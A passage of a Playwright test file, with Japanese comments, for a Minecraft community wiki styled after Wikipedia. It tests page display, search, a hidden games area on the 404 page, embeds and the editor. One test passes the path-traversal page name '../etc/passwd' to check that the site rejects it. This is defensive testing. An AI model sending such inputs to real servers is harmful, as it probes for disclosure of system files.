// サイトの画面テスト。手元の Worker（npm run dev。.dev.vars に DEV_LOGIN=1）に対して動かす。
// ログインは Discord の代わりに /auth/dev-login を使う。外部のサービスには接続しない。
// スクリーンショットは test-results/screenshots/ に保存する。
import { test, expect } from '@playwright/test';

const SHOTS = 'test-results/screenshots';
const enc = encodeURIComponent;
/** 記事の数（サーバーの記事の一覧から。記事が増えてもテストを直さなくてよいように） */
const pageCount = (page) => page.evaluate(() => fetch('/pages/index.json', { cache: 'no-store' }).then((r) => r.json()).then((l) => l.length));
/** 実行ごとにちがう名前（同じデータベースで何度テストしてもぶつからないように） */
const uniq = (s) => `${s}${Date.now().toString(36)}${Math.floor(Math.random() * 1e4)}`;

/** 手元だけのログイン（Discord の代わり）。そのまま return の画面を開く */
async function login(page, { id = uniq('u'), name = 'テストさん', verified = false, admin = false } = {}, returnTo = '/') {
  const uid = admin ? 'dev-admin' : id;
  await page.goto(`/auth/dev-login?id=${enc(uid)}&name=${enc(name)}${verified ? '&verified=1' : ''}&return=${enc(returnTo)}`);
  return uid;
}

/** クリップボードの中身（Windows は改行が CRLF になるので LF にそろえる） */
const readClipboard = (page) => page.evaluate(() => navigator.clipboard.readText()).then((t) => t.split(String.fromCharCode(13)).join(''));

/** 共通の準備：エラーの記録、クリップボードの許可 */
async function setup(page, context) {
  const errors = [];
  page.on('pageerror', (e) => errors.push(`pageerror: ${e.message}`));
  page.on('console', (m) => {
    if (m.type() !== 'error') return;
    // 記事が無いページは、検索エンジンのために 404 で返す。その「ページそのものの 404」だけは数えない
    if (/status of 404/.test(m.text()) && m.location().url === page.url()) return;
    errors.push(`console: ${m.text()}`);
  });
  if (context) {
    await context.grantPermissions(['clipboard-read', 'clipboard-write'], { origin: 'http://localhost:8787' });
  }
  return { errors };
}

test.describe('閲覧', () => {
  test('メインページが Wikipedia 風に表示される', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/');
    await expect(page.locator('#firstHeading')).toHaveText('メインページ');
    await expect(page).toHaveTitle('VoiceMC Wiki - みんなで作る攻略・ルール集');
    await expect(page.locator('#siteSub')).toHaveText('出典: VoiceMC Wiki');
    await expect(page.locator('#p-logo .logo-name')).toHaveText('VoiceMC Wiki');
    await expect(page.locator('#ca-view')).toHaveClass(/selected/);
    await expect(page.locator('#ca-edit a')).toHaveAttribute('href', `edit.html?p=${enc('メインページ')}`);
    await expect(page.locator('#ca-history a')).toHaveAttribute('href', `./?special=history&p=${enc('メインページ')}`);
    await expect(page.locator('#pt-login a')).toHaveText('Discord でログイン');
    await expect(page.locator('#mw-content-text table.wikitable')).toBeVisible();

    // 見た目：h1 の下線、明朝系の見出し、青いリンク、本文の箱の左の青い線
    const style = await page.evaluate(() => {
      const cs = (sel) => getComputedStyle(document.querySelector(sel));
      return {
        h1Border: cs('#firstHeading').borderBottomStyle,
        h1Font: cs('#firstHeading').fontFamily,
        h2Font: cs('#mw-content-text > h2').fontFamily,
        link: cs('#mw-content-text a.wikilink:not(.new)').color,
        contentBorder: cs('#content').borderLeftColor,
        bg: cs('body').backgroundColor,
      };
    });
    expect(style.h1Border).toBe('solid');
    expect(style.h1Font).toMatch(/Georgia|Mincho/);
    expect(style.h2Font).toMatch(/Georgia|Mincho/);
    expect(style.link).toBe('rgb(6, 69, 173)');
    expect(style.contentBorder).toBe('rgb(167, 215, 249)');
    expect(style.bg).toBe('rgb(246, 246, 246)');

    // ロゴ・ライセンス・Minecraft の注意書き・メニュー
    expect(await page.locator('#p-logo img').evaluate((img) => img.naturalWidth)).toBe(192);
    await expect(page.locator('#footer-info-license')).toContainText('CC BY-SA 4.0');
    await expect(page.locator('#footer-info-license a[rel~="license"]')).toHaveAttribute('href', /creativecommons\.org\/licenses\/by-sa\/4\.0/);
    await expect(page.locator('#footer-info-minecraft')).toContainText('Mojang');
    await expect(page.locator('#n-howto a')).toHaveText('投稿のしかた');
    await expect(page.locator('#n-terms a')).toHaveText('利用規約');

    await page.screenshot({ path: `${SHOTS}/01-main-page.png`, fullPage: true });
    expect(errors).toEqual([]);
  });

  test('内部リンクは青、存在しないページは赤リンクで作成画面へ', async ({ page }) => {
    const { errors } = await setup(page);
    // 記事はみんなが書き足すので、無いページへのリンクは、メインページの Markdown に足して試す
    await page.route((url) => decodeURIComponent(url.pathname) === '/pages/メインページ.md', async (route) => {
      const res = await route.fetch();
      await route.fulfill({ response: res, body: `${await res.text()}

[[まだ無いページ]]
` });
    });
    await page.goto('/');
    const blue = page.locator('#mw-content-text a.wikilink', { hasText: 'はじめかた' }).first();
    await expect(blue).not.toHaveClass(/new/);
    await expect(blue).toHaveAttribute('href', `./?p=${enc('はじめかた')}`);

    const red = page.locator('#mw-content-text a.wikilink.new', { hasText: 'まだ無いページ' }).first();
    await expect(red).toHaveAttribute('href', `edit.html?p=${enc('まだ無いページ')}`);
    await expect(red).toHaveAttribute('title', 'まだ無いページ（存在しないページ）');
    expect(await red.evaluate((a) => getComputedStyle(a).color)).toBe('rgb(186, 0, 0)');

    await red.click();
    await expect(page).toHaveURL(/edit(\.html)?\?p=/);
    await expect(page.locator('#firstHeading')).toHaveText('「まだ無いページ」を作成中');
    await expect(page.locator('#wpTitle')).toHaveValue('まだ無いページ');
    await expect(page.locator('#wpTitle')).not.toHaveAttribute('readonly', '');
    await expect(page.locator('#ca-create')).toHaveClass(/selected/);
    expect(errors).toEqual([]);
  });

  test('見出しが 3 つ以上あると目次ができる', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto(`/?p=${enc('はじめかた')}`);
    const toc = page.locator('#toc');
    await expect(toc).toBeVisible();
    await expect(toc.locator('.toctitle h2')).toHaveText('目次');
    const numbers = await toc.locator('.tocnumber').allTextContents();
    expect(numbers).toEqual(['1', '2', '2.1', '3', '4', '5', '6']);
    await expect(toc.locator('.toctext').nth(2)).toHaveText('ボイスチャットを使うには');

    const order = await page.evaluate(() => [...document.querySelector('#mw-content-text').children].map((e) => e.id || e.tagName).slice(0, 4));
    expect(order[0]).toBe('P');
    expect(order.indexOf('toc')).toBeGreaterThan(0);
    expect(order.indexOf('toc')).toBeLessThan(order.indexOf('参加する前に'));

    await toc.locator('a', { hasText: '便利なコマンド' }).click();
    await expect(page).toHaveURL(new RegExp(`#${enc('便利なコマンド')}$`));

    await toc.locator('.toctoggle').click();
    await expect(toc.locator('> ul')).toBeHidden();
    await expect(toc.locator('.toctoggle')).toHaveText('表示');
    expect(errors).toEqual([]);
  });

  test('外部リンクは別タブ・noopener noreferrer nofollow', async ({ page }) => {
    await setup(page);
    await page.goto('/');
    const ext = page.locator('#mw-content-text a[href="https://www.vcmc.jp/"]');
    await expect(ext).toHaveAttribute('rel', 'noopener noreferrer nofollow');
    await expect(ext).toHaveAttribute('target', '_blank');
    await expect(ext).toHaveClass(/external/);
    await expect(page.locator('#mw-content-text a.wikilink').first()).not.toHaveAttribute('target', '_blank');
  });

  test('存在しないページは「このページを作成する」を出す', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto(`/?p=${enc('まだ無いページ')}`);
    await expect(page.locator('#firstHeading')).toHaveText('まだ無いページ');
    await expect(page.locator('.noarticletext')).toContainText('という名前のページはありません');
    await expect(page.locator('#create-page-link')).toHaveAttribute('href', `edit.html?p=${enc('まだ無いページ')}`);
    await expect(page.locator('#ca-history')).toHaveCount(0);
    await page.screenshot({ path: `${SHOTS}/02-missing-page.png` });
    expect(errors).toEqual([]);
  });

  test('不正なページ名はエラー表示', async ({ page }) => {
    await setup(page);
    await page.goto(`/?p=${enc('../etc/passwd')}`);
    await expect(page.locator('#firstHeading')).toHaveText('不正なページ名');
  });

  test('全ページ一覧・検索・おまかせ表示', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/?special=all');
    await expect(page.locator('#firstHeading')).toHaveText('全ページ一覧');
    await expect(page.locator('.mw-allpages-chunk li')).toHaveCount(await pageCount(page));

    await page.locator('#searchInput').fill('サーバー');
    await page.locator('#searchInput').press('Enter');
    await expect(page.locator('#firstHeading')).toHaveText('検索結果');
    await expect(page.locator('.mw-search-result')).not.toHaveCount(0);
    await expect(page.locator('.searchmatch').first()).toHaveText('サーバー');
    await expect(page.locator('.mw-search-createlink a.new')).toHaveText('サーバー');
    await page.screenshot({ path: `${SHOTS}/03-search.png` });

    await page.goto(`/?search=${enc('はじめかた')}`);
    await expect(page).toHaveURL(new RegExp(`\\?p=${enc('はじめかた')}$`));

    await page.goto(`/?search=${enc('ぜったいに無い言葉')}`);
    await expect(page.locator('.mw-search-nonefound')).toBeVisible();

    await page.goto('/?special=random');
    await expect(page).toHaveURL(/\?p=/);
    await expect(page.locator('#firstHeading')).not.toHaveText('');
    expect(errors).toEqual([]);
  });

  test('利用規約・ライセンス・投稿のしかたのページ', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto(`/?p=${enc('利用規約')}`);
    await expect(page.locator('#mw-content-text > h2').first()).toHaveText('第1条 本 Wiki について');
    await expect(page.locator('#mw-content-text')).toContainText('CC BY-SA 4.0');
    await page.goto(`/?p=${enc('ライセンス')}`);
    await expect(page.locator('#mw-content-text')).toContainText('出典：VoiceMC Wiki');
    await expect(page.locator('#mw-content-text a[href*="legalcode.ja"]')).toHaveAttribute('rel', /noopener/);
    await page.goto(`/?p=${enc('投稿のしかた')}`);
    const imgs = page.locator('#mw-content-text img');
    await expect(imgs).toHaveCount(2);
    for (const img of await imgs.all()) {
      await img.scrollIntoViewIfNeeded();
      await expect.poll(() => img.evaluate((i) => i.complete && i.naturalWidth)).toBeGreaterThan(0);
    }
    await page.screenshot({ path: `${SHOTS}/04-howto.png`, fullPage: true });
    expect(errors).toEqual([]);
  });
});

test.describe('404 とかくしゲーム', () => {
  const only404 = (errors) => errors.filter((e) => !/status of 404/.test(e));

  test('存在しない URL では 404 ページを出し、リンクはサイトの一番上を基準に動く', async ({ page }) => {
    const { errors } = await setup(page);
    const res = await page.goto(`/foo/${enc('はじめかた')}`);
    expect(res.status()).toBe(404);
    await expect(page.locator('#firstHeading')).toHaveText('ページが見つかりません');
    await expect(page.locator('.notfound-art')).toBeVisible();
    await expect(page.locator('#secret-games')).toBeHidden();
    await expect(page.locator('.notfound a', { hasText: '「はじめかた」を検索する' })).toBeVisible();
    await expect(page.locator('.notfound-hint')).toContainText('404 をよく見ると');
    await page.screenshot({ path: `${SHOTS}/17-404.png`, fullPage: true });
    await page.locator('.notfound a', { hasText: 'メインページへ行く' }).click();
    await expect(page).toHaveURL('http://localhost:8787/');
    await expect(page.locator('#firstHeading')).toHaveText('メインページ');
    expect(only404(errors)).toEqual([]);
  });

  test('404 を 3 回クリックするとゲームセンターが開き、ほりほりチャレンジで遊べる', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/no-such-page');
    const art = page.locator('.notfound-art');
    await art.click();
    await art.click();
    await expect(page.locator('#secret-games')).toBeHidden();
    await art.click();
    await expect(page.locator('#secret-games')).toBeVisible();
    await expect(page.locator('.games-menu-item')).toHaveCount(10);
    await expect(page.locator('#game-mine')).toHaveAttribute('aria-pressed', 'true');
    await page.getByRole('button', { name: 'スタート' }).click();
    const block = page.locator('.game-mine-block');
    for (let i = 0; i < 25; i++) await block.click();
    await expect(page.locator('.game-hud')).not.toContainText('スコア 0　');
    await expect(page.locator('.game-info')).toContainText('を掘った！');
    await page.screenshot({ path: `${SHOTS}/18-games-mine.png`, fullPage: true });
    expect(only404(errors)).toEqual([]);
  });

  test('↑↑↓↓←→←→BA でも開く', async ({ page }) => {
    await setup(page);
    await page.goto('/no-such-page');
    for (const k of ['ArrowUp', 'ArrowUp', 'ArrowDown', 'ArrowDown', 'ArrowLeft', 'ArrowRight', 'ArrowLeft', 'ArrowRight', 'b', 'a']) {
      await page.keyboard.press(k);
    }
    await expect(page.locator('#secret-games')).toBeVisible();
  });

  test('#games で開き、よけろ・鉱石あわせ・はんのう速度も遊べる', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/404.html#games');
    await expect(page.locator('#secret-games')).toBeVisible();

    // よけろ！落ちブロック
    await page.locator('#game-dodge').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    await page.keyboard.down('ArrowLeft');
    await page.waitForTimeout(700);
    await page.keyboard.up('ArrowLeft');
    await expect(page.locator('.game-hud')).not.toContainText('スコア 0　');
    await page.screenshot({ path: `${SHOTS}/19-games-dodge.png` });

    // 鉱石あわせ（答えを見て全部そろえる）
    await page.locator('#game-memory').click();
    const cards = page.locator('.game-card');
    await expect(cards).toHaveCount(16);
    const ores = await cards.evaluateAll((els) => els.map((e) => e.getAttribute('data-ore')));
    const done = new Set();
    for (let i = 0; i < ores.length; i++) {
      if (done.has(i)) continue;
      const j = ores.findIndex((o, k) => k !== i && o === ores[i]);
      await cards.nth(i).click();
      await cards.nth(j).click();
      done.add(i); done.add(j);
    }
    await expect(page.locator('.game-info')).toContainText('8 回でクリア');
    await page.screenshot({ path: `${SHOTS}/20-games-memory.png` });

    // はんのう速度
    await page.locator('#game-reaction').click();
    const panel = page.locator('.game-reaction-panel');
    await panel.click();
    await expect(panel).toHaveClass(/ready/, { timeout: 6000 });
    await panel.click();
    await expect(page.locator('.game-info')).toContainText('ミリ秒');
    expect(only404(errors)).toEqual([]);
  });

  test('ほりほりチャレンジの CPS 測定', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/404.html#games');
    await page.getByRole('button', { name: 'CPS測定（10秒）' }).click();
    await page.getByRole('button', { name: 'スタート' }).click();
    const block = page.locator('.game-mine-block');
    for (let i = 0; i < 20; i++) await block.click();
    await expect(page.locator('.game-hud')).toContainText('クリック 20 回');
    await expect(page.locator('.game-cps')).toContainText('CPS');
    expect(Number((await page.locator('.game-hud').textContent()).match(/最高 (\d+) CPS/)[1])).toBeGreaterThan(0);
    expect(only404(errors)).toEqual([]);
  });

  test('どかんさがし：最初のマスは安全で、はたを立てられ、むずかしさを変えられる', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/404.html#games');
    await page.locator('#game-sweeper').click();
    const cells = page.locator('.sw-cell');
    await expect(cells).toHaveCount(81);
    await cells.nth(40).click();
    await expect(page.locator('.sw-cell.open').first()).toBeVisible();
    await expect(page.locator('.sw-cell.boom')).toHaveCount(0);
    const closed = page.locator('.sw-cell:not(.open)').first();
    await closed.click({ button: 'right' });
    await expect(page.locator('.sw-cell.flag')).toHaveCount(1);
    await expect(page.locator('.game-hud')).toContainText('はた 1');
    await page.screenshot({ path: `${SHOTS}/22-games-sweeper.png` });
    await page.getByRole('button', { name: 'ふつう' }).click();
    await expect(cells).toHaveCount(144);
    expect(only404(errors)).toEqual([]);
  });

  test('ブロックくずし・つみつみ鉱石・トロッコれっしゃが動く', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/404.html#games');

    await page.locator('#game-breakout').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    await page.keyboard.press(' ');
    await page.keyboard.down('ArrowLeft');
    await page.waitForTimeout(400);
    await page.keyboard.up('ArrowLeft');
    await expect(page.locator('.game-hud')).toContainText('ステージ 1');
    await page.screenshot({ path: `${SHOTS}/23-games-breakout.png` });

    await page.locator('#game-stack').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    for (const k of ['ArrowLeft', 'ArrowUp', ' ', 'ArrowRight', ' ', ' ']) await page.keyboard.press(k);
    await expect(page.locator('.game-hud')).not.toContainText('スコア 0　');
    await page.screenshot({ path: `${SHOTS}/24-games-stack.png` });

    await page.locator('#game-train').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    await page.keyboard.press('ArrowUp');
    await page.waitForTimeout(300);
    await expect(page.locator('.game-hud')).toContainText('車両 3');
    await page.screenshot({ path: `${SHOTS}/25-games-train.png` });
    expect(only404(errors)).toEqual([]);
  });

  test('スライムたたきとジャンプでのぼれ！が動く', async ({ page }) => {
    const { errors } = await setup(page);
    await page.goto('/404.html#games');

    await page.locator('#game-whack').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    let hit = false;
    for (let i = 0; i < 8 && !hit; i++) {
      const slime = page.locator('.whack-hole.up.slime, .whack-hole.up.gold').first();
      await slime.waitFor({ timeout: 4000 });
      await slime.click().catch(() => {});
      hit = !(await page.locator('.game-hud').textContent()).includes('スコア 0　');
    }
    expect(hit).toBe(true);
    await page.screenshot({ path: `${SHOTS}/26-games-whack.png` });

    await page.locator('#game-jump').click();
    await page.getByRole('button', { name: 'スタート' }).click();
    await page.waitForTimeout(500);
    await expect(page.locator('.game-hud')).not.toContainText('高さ 0 m');
    await page.screenshot({ path: `${SHOTS}/27-games-jump.png` });
    expect(only404(errors)).toEqual([]);
  });

  test('記事がない画面のかくし入口（⛏）からも行ける。スマホでもはみ出さない', async ({ page }) => {
    await setup(page);
    await page.setViewportSize({ width: 390, height: 844 });
    await page.goto(`/?p=${enc('まだ無いページ')}`);
    await page.locator('a.secret-games-link').click();
    await expect(page).toHaveURL(/\/404(\.html)?#games$/);
    await expect(page.locator('#secret-games')).toBeVisible();
    await page.locator('#game-memory').click();
    expect(await page.evaluate(() => document.documentElement.scrollWidth - window.innerWidth)).toBeLessThanOrEqual(0);
    await page.screenshot({ path: `${SHOTS}/21-games-mobile.png`, fullPage: true });
  });
});

test.describe('テストページ', () => {
  test('できることの見本が全部表示され、メニューから行ける', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');
    await page.route('https://mc-heads.net/**', (route) => route.fulfill({ contentType: 'image/png', body: PNG }));
    await page.route('https://platform.x.com/widgets.js', (route) => route.fulfill({
      contentType: 'text/javascript',
      body: "window.twttr={ready:function(f){f(window.twttr)},widgets:{createTweet:function(id,el){var d=document.createElement('div');d.className='mock-tweet';d.textContent='ポスト '+id;el.appendChild(d);return Promise.resolve(d)}}};",
    }));
    await page.goto('/');
    await expect(page.locator('#n-test a')).toHaveText('テストページ（練習用）');
    await page.locator('#n-test a').click();
    await expect(page.locator('#firstHeading')).toHaveText('テストページ');
    const body = page.locator('#mw-content-text');
    await expect(body.locator('#toc')).toBeVisible();
    await expect(body.locator('strong', { hasText: '太字' }).first()).toBeVisible();
    await expect(body.locator('em', { hasText: 'ななめ' })).toBeVisible();
    await expect(body.locator('del', { hasText: '打ち消し線' })).toBeVisible();
    await expect(body.locator('input[type="checkbox"]')).toHaveCount(2);
    await expect(body.locator('a.wikilink.new', { hasText: 'まだ誰も書いていないページ' })).toBeVisible();
    await expect(body.locator('a.external', { hasText: '公式サイト' })).toBeVisible();
    await expect(body.locator('table.wikitable')).toBeVisible();
    await expect(body.locator('.wiki-embed-x')).toHaveCount(1);
    await expect(body.locator('.wiki-embed-youtube')).toHaveCount(1);
    await expect(body.locator('img.skin-face')).toHaveCount(4);
    // 本文（Markdown）をそのままコピーできる
    await page.locator('#copy-source').click();
    await expect(page.locator('.copy-source-status')).toContainText('コピーしました');
    const md = await page.evaluate(() => fetch('pages/' + encodeURIComponent('テストページ') + '.md').then((r) => r.text()));
    expect(await readClipboard(page)).toBe(md.split(String.fromCharCode(13)).join(''));
    await body.locator('.wiki-embed-x .wiki-embed-load').click();
    await expect(body.locator('.mock-tweet')).toHaveText('ポスト 20');
    await page.screenshot({ path: `${SHOTS}/16-test-page.png`, fullPage: true });
    expect(errors).toEqual([]);
  });
});

test.describe('かんたん版', () => {
  const PAIRS = [
    ['利用規約', '利用規約（かんたん版）', 'みんなで仲よく'],
    ['ライセンス', 'ライセンス（かんたん版）', 'だれでも自由に使っていいよ'],
    ['画像のルール', '画像のルール（かんたん版）', '人の絵や画像を勝手に使わない'],
    ['Wikiの書き方', 'Wikiの書き方（かんたん版）', 'ふつうに文章を書けば OK'],
    ['投稿のしかた', '投稿のしかた（かんたん版）', '「投稿する」を押すだけ'],
  ];

  test('正式版の一番上から、それぞれのかんたん版に行ける', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    for (const [formal, easy, words] of PAIRS) {
      await page.goto(`/?p=${enc(formal)}`);
      const callout = page.locator('#mw-content-text > blockquote').first();
      await expect(callout).toContainText('むずかしい文章が苦手な人は');
      await callout.locator('a', { hasText: easy }).click();
      await expect(page.locator('#firstHeading')).toHaveText(easy);
      await expect(page.locator('#mw-content-text')).toContainText(words);
      await expect(page.locator('#mw-content-text a', { hasText: formal }).first()).toHaveAttribute('href', `./?p=${enc(formal)}`);
      await expect(page.locator('#mw-content-text a.new'), `${easy} に赤リンクがない`).toHaveCount(0);
    }
    expect(errors).toEqual([]);
  });

  test('まとめページ・メニュー・フッター・編集画面から行ける。かんたん版の投稿のしかたの画像も出る', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto('/');
    await expect(page.locator('#n-easy a')).toHaveText('かんたん版（はじめての人へ）');
    await expect(page.locator('#footer-places a', { hasText: 'かんたん版' })).toHaveAttribute('href', `./?p=${enc('かんたん版')}`);
    await page.locator('#n-easy a').click();
    await expect(page.locator('#firstHeading')).toHaveText('かんたん版');
    for (const [formal, easy] of PAIRS) {
      await expect(page.locator('#mw-content-text a.wikilink:not(.new)', { hasText: easy })).toHaveCount(1);
      await expect(page.locator('#mw-content-text a.wikilink:not(.new)').filter({ hasText: new RegExp(`^${formal}$`) })).toHaveCount(1);
    }
    await page.screenshot({ path: `${SHOTS}/14-easy-hub.png`, fullPage: true });

    await page.goto(`/?p=${enc('投稿のしかた（かんたん版）')}`);
    const imgs = page.locator('#mw-content-text img');
    await expect(imgs).toHaveCount(1);
    for (const img of await imgs.all()) {
      await img.scrollIntoViewIfNeeded();
      await expect.poll(() => img.evaluate((i) => i.complete && i.naturalWidth)).toBeGreaterThan(0);
    }
    await page.screenshot({ path: `${SHOTS}/15-howto-easy.png`, fullPage: true });

    await page.goto('/edit.html');
    await expect(page.locator('.edit-agree a', { hasText: 'かんたん版' })).toHaveAttribute('href', `./?p=${enc('利用規約（かんたん版）')}`);
    await expect(page.locator('.editnotice a', { hasText: 'かんたん版' })).toHaveAttribute('href', `./?p=${enc('Wikiの書き方（かんたん版）')}`);
    expect(errors).toEqual([]);
  });
});

test.describe('埋め込み（X・YouTube）とスキン', () => {
  // 1x1 の PNG（mc-heads.net の代わり）
  const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==', 'base64');

  async function mockServices(page) {
    const external = [];
    page.on('request', (r) => {
      const u = r.url();
      if (/platform\.(x|twitter)\.com|youtube-nocookie\.com|mc-heads\.net/.test(u)) external.push(u);
    });
    await page.route('https://platform.x.com/widgets.js', (route) => route.fulfill({
      contentType: 'text/javascript',
      body: `window.twttr = { ready: function (f) { f(window.twttr); }, widgets: { createTweet: function (id, el, opts) {
        window.__tweetOpts = opts;
        if (id === '404') return Promise.resolve(undefined);
        var d = document.createElement('div'); d.className = 'mock-tweet'; d.textContent = 'ポスト ' + id; el.appendChild(d);
        return Promise.resolve(d); } } };`,
    }));
    await page.route('https://www.youtube-nocookie.com/**', (route) => route.fulfill({ contentType: 'text/html', body: '<p>YouTube（モック）</p>' }));
    await page.route('https://mc-heads.net/**', (route) => route.fulfill({ contentType: 'image/png', body: PNG }));
    return external;
  }

  const SAMPLE = [
    '## 埋め込み',
    '[[埋め込み:https://x.com/jack/status/20?s=20]]',
    '',
    '[[埋め込み:https://x.com/someone/status/404]]',
    '',
    '[[埋め込み:https://youtu.be/jNQXAC9IVRw]]',
    '',
    '[[埋め込み:https://example.com/not-allowed]]',
    '',
    'スキン：[[スキン:Notch]] と [[スキン:jeb_|64]]',
    '',
    '外部の画像：![外](https://example.com/a.png)',
  ].join('\n');

  test('押すまで外部から読み込まず、押すと X と YouTube を表示する', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    const external = await mockServices(page);
    await page.goto('/edit.html');
    await page.locator('#wpTitle').fill('埋め込みのテスト');
    await page.locator('#wpTextbox1').fill(SAMPLE);
    await page.getByRole('tab', { name: 'プレビュー' }).click();
    const preview = page.locator('#wikiPreview');

    // カードとスキンの顔
    await expect(preview.locator('.wiki-embed-x')).toHaveCount(2);
    await expect(preview.locator('.wiki-embed-youtube')).toHaveCount(1);
    await expect(preview.locator('.wiki-embed-x').first()).toContainText('@jack のポスト');
    await expect(preview.locator('.wiki-embed-x').first().locator('a', { hasText: 'X で開く' })).toHaveAttribute('href', 'https://x.com/jack/status/20');
    await expect(preview.locator('.wiki-embed-error')).toContainText('埋め込めない URL');
    await expect(preview.locator('.external-image-blocked')).toHaveCount(1);
    const skins = preview.locator('img.skin-face');
    await expect(skins).toHaveCount(2);
    await expect(skins.nth(0)).toHaveAttribute('src', 'https://mc-heads.net/avatar/Notch/40');
    await expect(skins.nth(1)).toHaveAttribute('src', 'https://mc-heads.net/avatar/jeb_/128');
    await expect(skins.nth(1)).toHaveAttribute('width', '64');
    await expect(preview.locator('a.skin-link').first()).toHaveAttribute('href', 'https://namemc.com/profile/Notch');
    await expect(preview.locator('a.skin-link').first()).toHaveAttribute('target', '_blank');
    await expect(preview.locator('a.skin-link').first()).toContainText('Notch');
    await page.screenshot({ path: `${SHOTS}/12-embed-cards.png`, fullPage: true });
    expect(external.filter((u) => !/mc-heads\.net/.test(u)), 'X・YouTube はまだ読み込まない').toEqual([]);

    // X：1 つ押すと、ページ内の X のポストをまとめて表示。消えたポストはメッセージ
    await preview.locator('.wiki-embed-x .wiki-embed-load').first().click();
    await expect(preview.locator('.mock-tweet')).toHaveText('ポスト 20');
    await expect(preview.locator('.wiki-embed-x').first()).toHaveClass(/wiki-embed-loaded/);
    await expect(preview.locator('.wiki-embed-x').nth(1).locator('.wiki-embed-status')).toContainText('削除された');
    expect(await page.evaluate(() => window.__tweetOpts)).toMatchObject({ dnt: true, lang: 'ja' });
    expect(external.some((u) => /youtube-nocookie/.test(u)), 'YouTube はまだ').toBe(false);

    // YouTube
    await preview.locator('.wiki-embed-youtube .wiki-embed-load').click();
    await expect(preview.locator('.wiki-embed-youtube iframe')).toHaveAttribute('src', 'https://www.youtube-nocookie.com/embed/jNQXAC9IVRw');
    await page.screenshot({ path: `${SHOTS}/13-embed-loaded.png`, fullPage: true });
    expect(errors).toEqual([]);
  });

  test('X を読み込めないときはメッセージを出して、もう一度押せる', async ({ page, context }) => {
    await setup(page, context);
    await page.route('https://platform.x.com/widgets.js', (route) => route.abort('blockedbyclient'));
    await page.goto('/edit.html');
    await page.locator('#wpTextbox1').fill('[[埋め込み:https://x.com/jack/status/20]]');
    await page.getByRole('tab', { name: 'プレビュー' }).click();
    await page.locator('#wikiPreview .wiki-embed-load').click();
    await expect(page.locator('#wikiPreview .wiki-embed-status')).toContainText('X を読み込めませんでした');
    await expect(page.locator('#wikiPreview .wiki-embed-load')).toHaveText('もう一度表示する');
    await expect(page.locator('#wikiPreview .wiki-embed-load')).toBeEnabled();
  });

  test('書式ボタンで埋め込みとスキンを入れられ、おかしな URL や外部の画像は投稿の前に止める', async ({ page, context }) => {
    await setup(page, context);
    await login(page, {}, '/edit.html');
    await page.locator('#wpTitle').fill('ボタンのテスト');
    const ta = page.locator('#wpTextbox1');
    await ta.click();
    await page.keyboard.type('説明');
    await page.getByRole('button', { name: 'X・YouTube' }).click();
    await page.keyboard.type('https://x.com/jack/status/20');
    await page.keyboard.press('Control+End');
    await page.getByRole('button', { name: 'スキン' }).click();
    await page.keyboard.type('Notch');
    expect(await ta.inputValue()).toBe('説明\n\n[[埋め込み:https://x.com/jack/status/20]]\n[[スキン:Notch]]');

    await page.locator('#wpAgree').check();
    await ta.fill('[[埋め込み:https://example.com/a]]');
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result')).toContainText('埋め込めない URL');
    await ta.fill('![外](https://example.com/a.png)');
    await page.locator('#submit-button').click();
    await expect(page.locator('#submit-result')).toContainText('外部の画像');
  });
});

test.describe('編集', () => {
  test('既存ページの編集とプレビュー', async ({ page, context }) => {
    const { errors } = await setup(page, context);
    await page.goto(`/edit.html?p=${enc('はじめかた')}`);
    await expect(page.locator('#firstHeading')).toHaveText('「はじめかた」を編集中');
    await expect(page.locator('#wpTitle')).toHaveAttribute('readonly', '');
    await expect(page.locator('#wpTextbox1')).toHaveValue(/参加のしかた/);
    await expect(page.locator('#ca-edit')).toHaveClass(/selected/);

    const ta = page.locator('#wpTextbox1');
    await ta.click();
    await page.keyboard.press('Control+End');
    await page.keyboard.type('\n\n');
    await page.getByRole('button', { name: '見出し' }).click();
    await page.keyboard.type('追加した節');
    await page.keyboard.press('End');
    await page.keyboard.type('\n');
    await page.getByRole('button', { name: '太字' }).click();
    await page.keyboard.type('強調');
    await page.keyboard.press('End');
    await page.keyboard.type(' と ');
    await page.getByRole('button', { name: '内部リンク' }).click();
    await page.keyboard.type('よくある質問');
    const value = await ta.inputValue();
    expect(value).toContain('## 追加した節');
    expect(value).toContain('**強調**');
    expect(value).toContain('[[よくある質問]]');
    await page.keyboard.press('End');
    await page.getByRole('button', { name: '表', exact: true }).click();
    expect(await ta.inputValue()).toContain('| 見出し1 | 見出し2 |\n| --- | --- |');

    await page.getByRole('tab', { name: 'プレビュー' }).click();
    await expect(page.locator('#preview-pane')).toBeVisible();
    await expect(page.locator('#edit-pane')).toBeHidden();
    const preview = page.locator('#wikiPreview');
    await expect(preview.locator('h2', { hasText: '追加した節' })).toBeVisible();
    await expect(preview.locator('strong', { hasText: '強調' })).toBeVisible();
    const added = preview.locator('a.wikilink', { hasText: 'よくある質問' }).last();
    await expect(added).toBeVisible();
    await expect(added).not.toHaveClass(/new/);
    await expect(preview.locator('#toc')).toBeVisible();
